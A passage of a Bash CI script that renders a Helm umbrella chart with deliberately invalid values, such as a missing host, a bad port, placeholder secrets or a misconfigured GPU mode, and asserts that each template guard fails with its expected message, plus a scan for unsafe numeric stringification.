#!/usr/bin/env bash
# Exercises the chart's RENDER-TIME guards.
#
# Why this exists: `helm lint --strict` downgrades a template's `fail()`
# to an INFO line and exits 0 — verified on helm 3.16.3, which prints
# `level=INFO msg="funcMap fail"` for every guard it hits and still
# reports "0 chart(s) failed". So the one job that looked like it
# checked the guards could never fail on them. The two placeholder
# guards are disarmed in the render fixture the honest way: the
# fixture's `clientSecrets` carry lint-dummy values and its convergence
# envSecrets rows are complete, so nothing resolves to a placeholder —
# not a `failOnPlaceholderSecrets=false` switch (no CI render passes
# that; the flag stays ON everywhere). A
# guard that stopped firing — an inverted condition, a deleted `fail` —
# shipped green.
#
# This script renders the chart with the values each guard is supposed
# to reject and REQUIRES the render to fail, with the expected message.
# A guard that stops firing turns into a failure here.
#
# It also renders the documented valid configuration and requires it to
# SUCCEED: a guard that rejects a good deployment is a defect too.
#
# Every case below is the VALID configuration minus exactly one thing.
# The guards are evaluated in template order and the first one to fire
# wins, so a case that drops two values at once would only ever prove
# the earlier guard.
#
# COVERAGE: every guard an OPERATOR can reach has a case here (the
# enumeration is the `fail` sites of charts/genieai-umbrella/templates).
# The guards left without one are unreachable from values by construction:
#   - the envRows shape guards (a row that is not a map, a row without a
#     name, a row with neither value nor valueFrom) — the templates
#     build those rows, not the operator;
#   - the instance-count guards — the schema rejects a 0 first;
#   - the translation streamingEnabled guard — the schema types the
#     knob as a boolean and rejects a non-boolean first;
#   - the realm-file guard — it checks a file of the CHART, not a value.
#
# Usage: scripts/ci/render-guards-check.sh [chart-path]
#        CHART=charts/genieai-umbrella scripts/ci/render-guards-check.sh
set -uo pipefail

CHART="${1:-${CHART:-charts/genieai-umbrella}}"
NS="${NS:-genieai}"
RELEASE=test

fails=0

# The values a complete, valid release carries: the shared CI fixture
# (charts/ci/render-base-flags: deployment data, the client-secret
# tickets, and the convergence envSecrets rows the realm's $(env:VAR)
# placeholders resolve from) with the guard's own host and value names
# substituted in. Sourcing the fixture instead of copying it keeps this
# list from drifting off the configuration every other gate renders — a
# flag added to the fixture arrives here automatically.
valid_flags() {
  local ci="$(dirname "$CHART")/ci"
  sed \
    -e 's/ci-render\.local/guard.example.org/' \
    -e 's/ci-render@example\.org/ops@example.org/' \
    -e 's/no-reply@ci\.invalid/no-reply@guard.example.org/' \
    -e 's/smtp\.invalid/smtp.guard.example.org/' \
    "${ci}/render-base-flags"
}

# The same list minus the lines whose flag prefix matches $1.
valid_flags_except() {
  valid_flags | grep -v -- "$1"
}

# render_capture <flags...> — sets GUARD_OUTPUT and GUARD_RC for the
# four helpers below, so the render mechanics live in exactly one copy.
render_capture() {
  # --kube-version is explicit: without it helm compares the chart's
  # kubeVersion constraint against the Kubernetes version COMPILED INTO the
  # helm binary — so the same chart renders on one machine and fails on
  # another, and a helm release that ships a newer k8s breaks every
  # render in the pipeline. The version comes from the shared fixture
  # (charts/ci/kube-version), so the pipeline's renders, the CI jobs'
  # renders and the gate scripts' renders all target the SAME one; it is
  # the range's low bound (the CI validates against it; the laptop
  # cluster runs the high bound).
  #
  # GUARD_CHART / GUARD_KUBE_VERSION let a caller render a DIFFERENT chart
  # through the same helpers (env-prefixed on the helper call):
  # GUARD_CHART=<path> GUARD_KUBE_VERSION=<ver> expect_fail ... — the
  # identity-assets section (#3061) renders charts/genieai-identity-assets,
  # which carries no ci/kube-version fixture of its own, through the SAME
  # matcher discipline (the matcher lessons live in exactly one copy here,
  # not per-section copies). Unset, both fall back to ${CHART} and the
  # fixture read — every pre-existing caller is untouched.
  local chart="${GUARD_CHART:-${CHART}}"
  local kube="${GUARD_KUBE_VERSION:-$(cat "$(dirname "${CHART}")/ci/kube-version")}"
  GUARD_OUTPUT="$(helm template "${RELEASE}" "${chart}" -n "${NS}" --kube-version "${kube}" "$@" 2>&1)"
  GUARD_RC=$?
}

# expect_fail <label> <expected message fragment> <flags...>
expect_fail() {
  local label="$1" expected="$2"
  shift 2
  local output rc
  render_capture "$@"
  output="${GUARD_OUTPUT}"
  rc="${GUARD_RC}"
  if [ "${rc}" -eq 0 ]; then
    echo "FAIL: ${label} — the render SUCCEEDED; the guard did not fire"
    fails=$((fails + 1))
    return
  fi
  # In-process substring test, NOT `printf | grep -qF`: this matcher
  # misjudged a match as a miss TWICE in CI (runner-agnostic, expected
  # bytes verbatim in the captured output, never reproducible locally
  # with either GNU or busybox grep in isolation) — the pipe + early-exit
  # `-q` + `pipefail` class is the only judge that can produce that
  # verdict, so the test runs in the shell with no pipe and no grep.
  if [[ "${output}" != *"${expected}"* ]]; then
    echo "FAIL: ${label} — the render failed, but not with the expected message:"
    printf '%s\n' "${output}" | head -6
    fails=$((fails + 1))
    return
  fi
  echo "PASS: ${label} — guard fired"
}

# expect_ok <label> <flags...>
expect_ok() {
  local label="$1"
  shift
  local output rc
  render_capture "$@"
  output="${GUARD_OUTPUT}"
  rc="${GUARD_RC}"
  if [ "${rc}" -ne 0 ]; then
    echo "FAIL: ${label} — the render was REJECTED by a guard:"
    printf '%s\n' "${output}" | head -6
    fails=$((fails + 1))
    return
  fi
  echo "PASS: ${label} — render accepted"
}

# expect_kube_version_rejected <label> <kubernetes version> [flags...]
#   The chart declares the Kubernetes range it is validated on (Chart.yaml
#   kubeVersion). Helm compares that constraint against the version
#   COMPILED INTO the helm binary unless the version is passed
#   explicitly — so a chart whose range drifts from what the pipeline
#   renders against renders on one machine and fails on another. This
#   case pins the range: a version outside it must be refused BY NAME,
#   and the refusal must be about kubeVersion (a render failing for
#   another reason would satisfy a weaker assertion).
expect_kube_version_rejected() {
  local label="$1" version="$2"; shift 2
  local output rc
  output="$(helm template "${RELEASE}" "${CHART}" -n "${NS}" --kube-version "${version}" "$@" 2>&1)"
  rc=$?
  if [ "${rc}" -eq 0 ]; then
    echo "FAIL: ${label} — the render SUCCEEDED on Kubernetes ${version}; the chart's kubeVersion does not exclude it"
    fails=$((fails + 1))
    return
  fi
  # Same in-process matcher as expect_fail (no pipe, no external grep).
  if [[ "${output}" != *"kubeVersion"* ]]; then
    echo "FAIL: ${label} — the render failed on Kubernetes ${version}, but not on the kubeVersion constraint:"
    printf '%s\n' "${output}" | head -4
    fails=$((fails + 1))
    return
  fi
  echo "PASS: ${label} — the chart refuses Kubernetes ${version} by name"
}

# expect_render_contains <label> <needle> <flags...>
#   The render must SUCCEED and its output must carry <needle> — the
#   positive half the expect_fail/expect_ok pair cannot express: a gate
#   or assertion whose branch stops rendering leaves every negative
#   guard green.
expect_render_contains() {
  local label="$1" needle="$2"
  shift 2
  local matches
  render_capture "$@"
  if [ "${GUARD_RC}" -ne 0 ]; then
    echo "FAIL: ${label} — the render FAILED:"
    printf '%s\n' "${GUARD_OUTPUT}" | head -6
    fails=$((fails + 1))
    return
  fi
  # grep -c, never -q: under pipefail, -q's early exit on the first
  # match SIGPIPEs the 700 KB render's writer and the pipeline reports
  # 141 — a match counted as a miss. -c reads the whole input. An empty
  # count (a killed grep) FAILS the guard: no evidence is not a pass.
  matches="$(printf '%s' "${GUARD_OUTPUT}" | grep -cF -- "${needle}")" || true
  if [ "${matches:-0}" -lt 1 ]; then
    echo "FAIL: ${label} — the render succeeded but does not contain: ${needle}"
    fails=$((fails + 1))
    return
  fi
  echo "PASS: ${label} — rendered output carries the assertion"
}

# expect_render_contains_all <label> <needle> [more-needles...] -- [flags...]
#   The render-global sibling of expect_doc_contains_all: ONE render,
#   every needle checked against the whole output (the needles must be
#   unique across the render — they name one document's fact each). One
#   helm template instead of one per needle: the flags are shared, only
#   the assertions differ.
expect_render_contains_all() {
  local label="$1"; shift
  local needles=()
  while [ "${1:-}" != "--" ]; do needles+=("$1"); shift; done
  shift
  local misses=0 needle count
  render_capture "$@"
  if [ "${GUARD_RC}" -ne 0 ]; then
    echo "FAIL: ${label} — the render FAILED:"
    printf '%s\n' "${GUARD_OUTPUT}" | head -6
    fails=$((fails + 1))
    return
  fi
  for needle in "${needles[@]}"; do
    count="$(printf '%s' "${GUARD_OUTPUT}" | grep -cF -- "${needle}")" || true
    if [ "${count:-0}" -lt 1 ]; then
      echo "FAIL: ${label} — the render does not contain: ${needle}"
      misses=1
    fi
  done
  if [ "${misses}" -eq 1 ]; then
    fails=$((fails + 1))
    return
  fi
  echo "PASS: ${label} — rendered output carries every assertion"
}

# expect_route_match <label> <path-value> [flags...]
#   The backend's HTTPRoute rule must carry an EXACT match on <path-value>.
#
#   Why Exact and not PathPrefix: Gateway API matches a PathPrefix on PATH
#   ELEMENTS — "/api-docs" covers "/api-docs" and "/api-docs/..." but NOT
#   "/api-docs.json", which is a different element. nginx in the Compose
#   deployment matches by RAW prefix ("location /api-docs"), so the two
#   edges do not express a prefix the same way, and the gap only shows on
#   the Kubernetes side. Live evidence on the 1.37 cluster: the edge
#   answered "/api-docs.json" with the SPA's index.html (text/html) while
#   the backend answers the same path with application/json.
#
#   The needle is SCOPED to the rule block that names the backend: the
#   render carries the path value only inside that rule, so the assertion
#   discriminates (removing the rule drops the value) instead of matching
#   the same text somewhere else in the manifest.
expect_route_match() {
  local label="$1" value="$2"; shift 2
  render_capture "$@"
  if [ "${GUARD_RC}" -ne 0 ]; then
    echo "FAIL: ${label} — the render FAILED:"
    printf '%s\n' "${GUARD_OUTPUT}" | head -6
    fails=$((fails + 1))
    return
  fi
  # The rule block that routes to the backend: the HTTPRoute rule whose
  # backendRefs name the backend Service. The render carries a Service
  # named "backend" too, so the selector must be the ROUTE rule.
  #
  # The rules are siblings under "rules:", each one a "- matches:" list
  # followed by its "backendRefs:". A rule is recognised by its
  # "- name: backend" inside backendRefs — so the block is captured
  # BACKWARDS: awk keeps the pending rule in a buffer and prints it only
  # once the backend name has been seen in it.
  local block
  block="$(printf '%s' "${GUARD_OUTPUT}" | awk '
    # a rule starts at its "- matches:" line
    /^ +- matches:/ { pending = $0 "\n"; next }
    # inside a rule: keep the lines until the rule is resolved
    pending != "" {
      pending = pending $0 "\n"
      # the backend reference resolves the rule
      if ($0 ~ /^ +- name: backend$/) { printf "%s", pending; exit }
      # a new rule starts before this one was resolved: drop it
      if ($0 ~ /^ +- matches:/) { pending = $0 "\n" }
    }
  ')"
  if [ -z "${block}" ]; then
    echo "FAIL: ${label} — the render carries no route rule to the backend"
    fails=$((fails + 1))
    return
  fi
  # The path value must be there, and the rule that carries it must be an
  # Exact one: a PathPrefix on the same value would NOT cover the
  # element, so the type is part of the assertion, not decoration.
  # Same in-process matcher as expect_fail (no pipe, no external grep).
  if [[ "${block}" != *"value: ${value}"* ]]; then
    echo "FAIL: ${label} — the backend route rule does not route ${value}:"
    printf '%s\n' "${block}" | head -12
    fails=$((fails + 1))
    return
  fi
  local exact
  exact="$(printf '%s\n' "${block}" | grep -B1 -F "value: ${value}" | grep -cE "^ +type: Exact$" || true)"
  if [ "${exact:-0}" -lt 1 ]; then
    echo "FAIL: ${label} — ${value} is not matched by an Exact rule:"
    printf '%s\n' "${block}" | head -12
    fails=$((fails + 1))
    return
  fi
  echo "PASS: ${label} — the backend route carries an Exact match on ${value}"
}

# doc_for <kind[:name-substring]>
#   Slice the FIRST matching document out of GUARD_OUTPUT (a previous
#   render_capture call). The selector is `kind` — first document of that
#   kind — or `kind:name-substring` — first document of that kind whose
#   `name:` carries the substring (the render carries one NetworkPolicy
#   per service, so a bare kind would always land on whichever one renders
#   first). Prints the document body on stdout, empty when nothing matches.
doc_for() {
  local spec="$1"
  local kind="${spec%%:*}" namesub=""
  [ "${spec}" != "${kind}" ] && namesub="${spec#*:}"
  printf '%s' "${GUARD_OUTPUT}" | awk -v k="${kind}" -v n="${namesub}" '
    $0 == "---" {
      if (f && (n == "" || matchname)) { printf "%s", buf; done=1; exit }
      f=0; matchname=0; buf=""; next
    }
    $0 == "kind: " k { f=1 }
    f {
      buf = buf $0 "\n"
      if (n != "" && index($0, "  name: ") == 1 && index($0, n) > 0) matchname=1
    }
    # `exit` still runs END (awk semantics): without the done flag the
    # matched document would print TWICE — harmless for a presence
    # assertion, fatal for a count.
    END { if (!done && f && (n == "" || matchname)) printf "%s", buf }
  '
}

# expect_doc_contains_all <label> <kind[:name-substring]> [needle...] -- [flags...]
#   The render must SUCCEED and the FIRST document matching the selector
#   must carry EVERY needle. Render-global needles are blind when a
#   value also appears in unrelated workloads (`cpu: 500m` matches the
#   frontend and keycloak blocks too); scoping the search to one
#   document makes each needle discriminate on its own.
#
#   A needle prefixed "N:" (a count, then a colon) requires EXACTLY N
#   matching lines instead of at least one — the form that pins a
#   per-field assignment (one readiness path, two /health paths) where a
#   presence check would pass a document that moved the field somewhere
#   else. The count is grep -c's own unit: LINES with a match — two
#   needles on one line count once.
expect_doc_contains_all() {
  local label="$1" spec="$2"; shift 2
  local kind="${spec%%:*}"
  local needles=()
  while [ "${1:-}" != "--" ]; do needles+=("$1"); shift; done
  shift
  local doc misses=0 needle count exact
  render_capture "$@"
  if [ "${GUARD_RC}" -ne 0 ]; then
    echo "FAIL: ${label} — the render FAILED:"
    printf '%s\n' "${GUARD_OUTPUT}" | head -6
    fails=$((fails + 1))
    return
  fi
  doc="$(doc_for "${spec}")"
  if [ -z "${doc}" ]; then
    echo "FAIL: ${label} — the render carries no ${spec} document"
    fails=$((fails + 1))
    return
  fi
  for needle in "${needles[@]}"; do
    exact=""
    if [[ "${needle}" =~ ^([0-9]+):(.*)$ ]]; then
      exact="${BASH_REMATCH[1]}"
      needle="${BASH_REMATCH[2]}"
    fi
    count="$(printf '%s' "${doc}" | grep -cF -- "${needle}")" || true
    if [ -n "${exact}" ]; then
      if [ "${count:-0}" -ne "${exact}" ]; then
        echo "FAIL: ${label} — the ${kind} document carries ${count:-0} matching lines for: ${needle} (expected exactly ${exact})"
        misses=1
      fi
    elif [ "${count:-0}" -lt 1 ]; then
      echo "FAIL: ${label} — the ${kind} document does not contain: ${needle}"
      misses=1
    fi
  done
  if [ "${misses}" -eq 1 ]; then
    fails=$((fails + 1))
    return
  fi
  echo "PASS: ${label} — the ${kind} document carries every assertion"
}

# scan_bare_stringify [templates-dir]
#   The env rows whose value expression stringifies a values-sourced
#   NUMBER the unsafe way — the #2800 class. A values-sourced number
#   decodes as float64, and a bare `| toString` / `printf "%v"` spells
#   integers >= 1e6 in scientific notation ("1e+06"): every render gate
#   stays green (they compare PARSED values, not rendered strings) and
#   a prefix-parsing consumer in the pod reads 1. The remedies are the
#   row helpers — `numEnvValue`, or an explicit `int | toString` — and
#   this scan is the gate that refuses the spelling everywhere, not
#   only on the route family the #2061 pin covers.
#
#   The scan is grep-class, so its bounds are printed facts, not
#   silences: a row is judged dangerous only when its OWN expression
#   carries the evidence — a values reference (`$var` / `.Values.`)
#   stringified bare, with a NUMERIC default literal (digits) or a
#   `printf "%v"`. A string knob through bare `toString` (a non-numeric
#   default, the common shape) is safe — float64 notation cannot fire
#   on text — and passes. A numeric default smuggled in through an
#   earlier binding assignment is INVISIBLE here (the row carries no
#   default literal); the render guards' expect_env_values cases remain
#   the bound for rendered output.
#
#   The verdict is a template scan, not a render, so it runs before the
#   render cases: a chart carrying one of these rows fails in one
#   poll instead of after the render machinery.
scan_bare_stringify() {
  # POSIX ERE only, and no GNU-only flags: the CI image carries busybox
  # grep (no --include, no \s). The file filter is a find; `$` is spelled
  # [$] because a mid-pattern $ is an anchor to some engines; \s is
  # [[:space:]]. Output order is sorted, so the verdict does not depend
  # on the directory walk's order.
  local dir="${1:-${CHART}/templates}"
  find "${dir}" -type f \( -name '*.yaml' -o -name '*.yml' -o -name '*.tpl' \) -print0 \
    | LC_ALL=C sort -z \
    | xargs -r -0 grep -HnE '\(dict "name" "[A-Za-z0-9_]+" "value" ' \
    | grep -E 'toString|printf "%v"' \
    | grep -v 'numEnvValue' \
    | grep -vE '\| int \| toString|int [$][A-Za-z_][A-Za-z0-9_]*[[:space:]]*\|[[:space:]]*toString|int \([^)]*\)[[:space:]]*\|[[:space:]]*toString' \
    | grep -E '[$][A-Za-z_][A-Za-z0-9_]*|\.Values\.' \
    | grep -E '\| default "?[0-9][0-9.]*"?|printf "%v"' \
    || true
}

# The scan's own firing proof, run on a throwaway fixture every
# invocation: the dangerous shapes (numeric default through bare
# toString, values ref through printf "%v") are flagged by name, and
# the shapes that must stay legal (numEnvValue, int | toString, a
# string knob's bare toString, a %s printf) are silent. A scan whose
# predicate regressed — loosened until the legal shapes fire, or
# tightened until the dangerous ones pass — fails here, in the same
# run that would otherwise ship it green.
stringify_fixture="$(mktemp -d)"
mkdir "${stringify_fixture}/templates"
cat > "${stringify_fixture}/templates/rows.yaml" <<'FIXTURE'
rows:
  - (dict "name" "DANGER_TOSTRING" "value" ($svc.docBudget | default "2000000" | toString))
  - (dict "name" "DANGER_UNQUOTED" "value" ($svc.docBudget | default 2000000 | toString))
  - (dict "name" "DANGER_PRINTF" "value" (printf "%v" $svc.docBudget))
  - (dict "name" "SAFE_NUM" "value" (include "genieai-umbrella.numEnvValue" (dict "value" $svc.docBudget "default" "2000000")))
  - (dict "name" "SAFE_INT" "value" ($svc.timeout | int | toString))
  - (dict "name" "SAFE_INT_DEFAULT" "value" ($svc.timeout | default "30" | int | toString))
  - (dict "name" "SAFE_INT_PAREN" "value" (int ($svc.timeout | default "30") | toString))
  - (dict "name" "SAFE_STR" "value" ($svc.realm | default "genie" | toString))
  - (dict "name" "SAFE_PRINTF" "value" (printf "%s" $svc.name))
  - (dict "name" "SAFE_NUM_TOSTRING" "value" (include "genieai-umbrella.numEnvValue" (dict "value" $svc.docBudget "default" "2000000")) | toString)
FIXTURE
stringify_hits="$(scan_bare_stringify "${stringify_fixture}")"
stringify_misses=0
for expected in DANGER_TOSTRING DANGER_UNQUOTED DANGER_PRINTF; do
  if ! printf '%s\n' "${stringify_hits}" | grep -cF -- "${expected}" >/dev/null; then
    echo "FAIL: the bare-stringify scan no longer flags ${expected} — the #2800 class is regrowable again"
    stringify_misses=1
  fi
done
for safe in SAFE_NUM SAFE_INT SAFE_INT_DEFAULT SAFE_INT_PAREN SAFE_STR SAFE_PRINTF SAFE_NUM_TOSTRING; do
  if printf '%s\n' "${stringify_hits}" | grep -cF -- "${safe}" >/dev/null; then
    echo "FAIL: the bare-stringify scan flags the legal shape ${safe} — it is too wide to keep"
    stringify_misses=1
  fi
done
if [ "${stringify_misses}" -eq 0 ]; then
  echo "PASS: the bare-stringify scan flags the dangerous rows and stays silent on the legal ones"
else
  fails=$((fails + 1))
fi
rm -rf "${stringify_fixture}"

# The real chart against the same predicate: any hit is a row the
# #2800 sweep missed or a row that grew back.
bare_hits="$(scan_bare_stringify)"
if [ -n "${bare_hits}" ]; then
  echo "FAIL: env rows stringify a values-sourced number the unsafe way — a value >= 1e6 renders '1e+06' and a prefix-parsing consumer reads 1 (#2800 class). Route the row through numEnvValue or an explicit int | toString:"
  printf '%s\n' "${bare_hits}"
  fails=$((fails + 1))
else
  echo "PASS: no env row stringifies a values-sourced number through bare toString / printf \"%v\""
fi

# 1. The public hostname is deployment data: the issuer is unresolvable
#    without it.
expect_fail "ingress.host is required" \
  "ingress.host is required" \
  $(valid_flags_except "ingress.host")

# 2. The operator contact: a realm with no admin contact is unusable.
expect_fail "data.keycloak.adminEmail is required" \
  "data.keycloak.adminEmail is required" \
  $(valid_flags_except "adminEmail")

# 3. The mail server: the realm verifies addresses and resets passwords
#    by default, and a realm that sends mail needs a mail server.
expect_fail "verifyEmail without smtp" \
  "data.keycloak.verifyEmail=true requires data.keycloak.smtp" \
  $(valid_flags_except "smtp.")

expect_fail "resetPasswordAllowed without smtp" \
  "data.keycloak.resetPasswordAllowed=true requires data.keycloak.smtp" \
  $(valid_flags_except "smtp.") --set data.keycloak.verifyEmail=false

# 3c. The progress deadline is a NUMBER of seconds, and a window under
#     one second is the pathology the knob exists to remove (the
#     Deployment reports ProgressDeadlineExceeded before its pod can
#     start, and Helm then uninstalls the release). The schema rejects
#     the non-integer and the sub-second values; the template guard
#     catches whatever the schema lets through.
expect_fail "a zero per-service progress deadline" \
  "progressDeadlineSeconds" \
  $(valid_flags) --set services.backend.progressDeadlineSeconds=0

expect_fail "a boolean per-service progress deadline" \
  "progressDeadlineSeconds" \
  $(valid_flags) --set services.backend.progressDeadlineSeconds=true

#     The template guard sits BEHIND the schema only for the services
#     the schema types: the OPEA deployments read services.<name> at
#     render time and are untyped. The OPEA tier is OFF in this fixture,
#     so the case enables it — otherwise chatqna is not rendered at all
#     and the key is read by nobody. This pins the TEMPLATE guard
#     itself; the two cases above would stay green if the template
#     guard were deleted outright.
expect_fail "a boolean deadline on a schema-less service (template guard, not schema)" \
  "of type bool" \
  $(valid_flags) --set opea.enabled=true \
  --set opea.legacyQuery.enabled=true \
  --set opea.gpu.nodeHost=https://gpu.ci-render.local:444 \
  --set services.chatqna.progressDeadlineSeconds=true

#     An explicit `null` clears the knob back to the default (the same
#     cleared-knob convention the verifyEmail case pins). The needle
#     names the VALUE, not just the field: the template's default
#     literal and values.yaml's are two independent constants, and a
#     drift between them ships green anywhere else.
expect_render_contains "a cleared global progress deadline falls back to the default" \
  "progressDeadlineSeconds: 1800" \
  $(valid_flags) --set global.progressDeadlineSeconds=null

# 3b. A CLEARED knob is not an "off" knob. Helm deletes a key an
#     overlay sets to null, so the template reads it as absent — and
#     the fallback it applies must be the one values.yaml declares.
#     Both knobs are declared `true`, so a nulled knob must still be
#     true: with a `false` fallback the guard stopped firing AND the
#     realm was imported with verification and password reset off,
#     the opposite of the documented default, with no error anywhere.
expect_fail "a cleared verifyEmail knob" \
  "data.keycloak.verifyEmail=true requires data.keycloak.smtp" \
  $(valid_flags_except "smtp.") --set data.keycloak.verifyEmail=null

expect_fail "a cleared resetPasswordAllowed knob" \
  "data.keycloak.resetPasswordAllowed=true requires data.keycloak.smtp" \
  $(valid_flags_except "smtp.") --set data.keycloak.verifyEmail=false \
  --set data.keycloak.resetPasswordAllowed=null

# 4. The placeholder-secret guard (the chart default is true). The
#    shared CI render fixture switches it OFF, so nothing else in the
#    pipeline exercises it.
expect_fail "placeholder client secret" \
  "data.keycloak.clientSecrets.proxyClient is empty or a placeholder" \
  $(valid_flags_except "clientSecrets.")

# 5. The realm's own placeholders: every $(env:VAR) the realm body
#    carries must be exported by a convergence envSecrets row, or kcc
#    fails at import with an opaque parse error.
expect_fail "unresolved realm placeholder" \
  'references $(env:EMAIL_PASSWORD)' \
  $(valid_flags_except "convergence.envSecrets")

# 6. An IPv6-literal public host cannot be split into hostname and
#    port, and the edge would render a silently wrong listener.
expect_fail "IPv6-literal ingress.host" \
  "IPv6 literal" \
  $(valid_flags_except "ingress.host") --set 'ingress.host=[2001:db8::1]:4443' --set ingress.enabled=true

# 7. The operator's environment is a MAP. A list of {name, value} rows
#    renders one variable named 0 whose value is the Go-map string, and
#    every default the chart declares beside it disappears — so the
#    chart refuses the shape instead of rendering it.
expect_fail "the environment is a map, not a list" \
  "the environment map must be a MAP" \
  $(valid_flags) --set 'services.frontend.env[0].name=FOO' --set 'services.frontend.env[0].value=bar'

# 8. The public port in ingress.host must be a port. Sprig's `int` is
#    lenient: "443x" becomes 0, and the Gateway listener renders
#    `port: 0` — the API server rejects the CR with "spec.listeners[1].
#    port: Invalid value: 0", naming a CR field instead of the values
#    key the operator typed. The guard lives in ingressHost, the parse
#    site every consumer reaches (the issuer, the CORS origin, both
#    CSP sets, the listeners), so it fires in the DEFAULT topology —
#    the TLS-gated listeners alone would not have covered it.
expect_fail "a non-numeric port in ingress.host" \
  "ingress.host carries an invalid port" \
  $(valid_flags) --set 'ingress.host=genieai.local:443x'

# 9. A port outside the TCP range is not a port.
expect_fail "an out-of-range port in ingress.host" \
  "ingress.host carries an out-of-range port" \
  $(valid_flags) --set 'ingress.host=genieai.local:99999'

# 10. An environment variable with no value is a typo, not an empty
#     string: sprig's `toString nil` produces the four-character text
#     "<nil>", which would reach the pod as a real value.
expect_fail "an environment variable with no value" \
  "has no value: declare an empty string" \
  $(valid_flags) --set 'services.frontend.env.FOO=null'

# tier_off_switches — the TWO switches of the agent-tier-OFF posture (the
#     agent tier off, the legacy family on so the backend still renders an
#     answering path). The switches alone: the caller's own flag set
#     (valid_flags or valid_flags_except) and any extra switches stay with
#     the caller, because the cases below each pin a different surface.
tier_off_switches() {
  printf '%s\n' --set agent.enabled=false --set opea.legacyQuery.enabled=true
}

# 11. The external GPU mode needs the GPU node it names. This is the
#     FIRST error an operator following the OPEA quickstart hits, and
#     every CI render that enables the tier passes a nodeHost — so a
#     regression that inverted or deleted the condition shipped green.
#     The case pins the OPEA surface (the agent tier off, the legacy
#     family on so the backend renders): the AGENT tier needs the same
#     endpoints and is covered by its own case below, and a case that
#     rode the agent's path would stop covering the OPEA one.
expect_fail "the external GPU mode without a node host" \
  "opea.gpu.mode=external requires opea.gpu.nodeHost" \
  $(valid_flags_except 'gpu.nodeHost') --set opea.enabled=true \
  $(tier_off_switches)

# 11b. The AGENT tier needs the same model endpoints (the LLM, the
#      embedding, the reranking and the translation endpoints): with the
#      tier on by default, a deployment that never configured the GPU
#      block hits the refusal. The message names the missing knob.
expect_fail "the agent tier without a GPU node host" \
  "opea.gpu.mode=external requires opea.gpu.nodeHost" \
  $(valid_flags_except 'gpu.nodeHost') --set agent.enabled=true

# 11c. The agent tier's IN-CLUSTER model endpoints are the OPEA tier's own
#      Services (vllm, tei, tei-reranker, vllm-translation): with the OPEA
#      tier off, the agent is wired to endpoints nothing creates and the
#      render said so nowhere. The refusal names both remedies. The valid
#      counterpart (the same flags with the OPEA tier on) must render: a
#      guard that rejects a good deployment is a defect too.
expect_fail "the agent tier with the in-cluster GPU mode and the OPEA tier off" \
  "agent.enabled is true with opea.gpu.mode=in-cluster and opea.enabled=false" \
  $(valid_flags) --set agent.enabled=true --set opea.gpu.mode=in-cluster

expect_ok "the agent tier with the in-cluster GPU mode and the OPEA tier on" \
  $(valid_flags) --set agent.enabled=true --set opea.gpu.mode=in-cluster --set opea.enabled=true

# 12. The GPU mode is a two-value switch.
expect_fail "an unknown opea.gpu.mode" \
  "unknown opea.gpu.mode" \
  $(valid_flags) --set opea.enabled=true --set opea.gpu.mode=weird

# 13. An IPv6 literal cannot be expressed as an ipBlock, so the egress
#     rule could never admit it.
expect_fail "an IPv6-literal GPU node host" \
  "an IPv6 literal" \
  $(valid_flags) --set opea.enabled=true --set 'opea.gpu.nodeHost=https://[2001:db8::1]:444'

# 13b. The egress port is derived from the URL's authority: a scheme-less
#      host matched nothing and the rule silently admitted TCP 443 while
#      the client dialed the node's port. The render must name the key.
expect_fail "a scheme-less GPU node host" \
  "carries no http:// or https:// scheme" \
  $(valid_flags) --set opea.enabled=true --set 'opea.gpu.nodeHost=10.0.0.110:444'

# 14. The ArangoDB mode is a two-value switch (neither is schema-enum'd).
expect_fail "an unknown data.arangodb.mode" \
  'data.arangodb.mode must be "single" or "cluster"' \
  $(valid_flags) --set data.arangodb.mode=weird

# 15. The namespace is the release namespace. Every object the chart
#     renders with an explicit namespace reads this value, so a
#     mismatch splits the release across two namespaces.
expect_fail "a namespace that is not the release namespace" \
  "must equal the release namespace" \
  $(valid_flags) --set namespace=other

# 16. A service enabled without a dependency-graph entry is not
#     validated by the pre-install dep-check hook — the hook IS the
#     contract, so the chart refuses the combination.
expect_fail "an enabled service with no dependency-graph entry" \
  "dependencyGraph.services has no 'frontend' entry" \
  $(valid_flags) --set dependencyGraph.services.frontend=null

# 17. Same for a data tier.
expect_fail "an enabled data tier with no dependency-graph entry" \
  "dependencyGraph.data has no 'postgres' entry" \
  $(valid_flags) --set dependencyGraph.data.postgres=null

# 18. Every convergence envSecrets row is operator-facing (each overlay
#     hand-writes five of them). A typo'd key rendered `name: null`, and
#     the API server rejected the whole Job at apply time with
#     "spec.template.spec.containers[0].env[N].name: Required value" —
#     naming neither the values key nor the row.
expect_fail "a convergence envSecrets row with a typo'd key" \
  'envSecrets[5] has no "envVar"' \
  $(valid_flags) --set 'data.keycloak.convergence.envSecrets[5].envvar=TYPO' \
  --set 'data.keycloak.convergence.envSecrets[5].secretName=foo' \
  --set 'data.keycloak.convergence.envSecrets[5].secretKey=bar'

# 19. A CLEARED block must degrade, not crash: the chart documents
#     `services.backend.translation: null` as the supported way to reset
#     that block to the derived defaults, and a helm TEST template
#     reading it unguarded turned it into a nil-pointer crash that named
#     the test pod instead of the values key.
expect_ok "a cleared translation block still renders" \
  $(valid_flags) --set services.backend.translation=null

# 20. A convergence row that is a SCALAR (the classic missing-dash YAML
#     mistake) must be rejected BY NAME, not crash whichever template
#     reads it first with a raw Go-template error. The shared fixture's
#     own rows would override a values file (--set beats -f), so the
#     case drops them and supplies the malformed row through a file.
scalar_rows="$(mktemp)"
trap 'rm -f "${scalar_rows}"' EXIT
cat > "${scalar_rows}" <<'YAML'
data:
  keycloak:
    convergence:
      envSecrets:
        - KC_PROXY_CLIENT_SECRET
YAML
expect_fail "a convergence envSecrets row that is not a map" \
  "must be a map {envVar, secretName, secretKey}" \
  $(valid_flags_except "convergence.envSecrets") -f "${scalar_rows}"

# 21. The envVar is an environment variable NAME: a numeric one passes
#     a non-empty check, renders as a YAML integer, and the API server
#     rejects the EnvVar name at apply time.
expect_fail "a convergence envSecrets row with a numeric envVar" \
  "is not an environment variable name" \
  $(valid_flags) --set 'data.keycloak.convergence.envSecrets[5].envVar=90210' \
  --set 'data.keycloak.convergence.envSecrets[5].secretName=foo' \
  --set 'data.keycloak.convergence.envSecrets[5].secretKey=bar'

# 22. The translation backend is DERIVED: an overlay that still sets it
#     gets a render that rejects the value by name instead of a silent
#     rewrite of what the operator asked for.
expect_fail "a translation backend the chart derives" \
  "services.backend.translation.backend is not a knob" \
  $(valid_flags) --set services.backend.translation.backend=gpu

# 23. The Keycloak CR needs a database: the chart renders exactly one
#     CNPG Cluster (the identity tier's), so turning the postgres tier
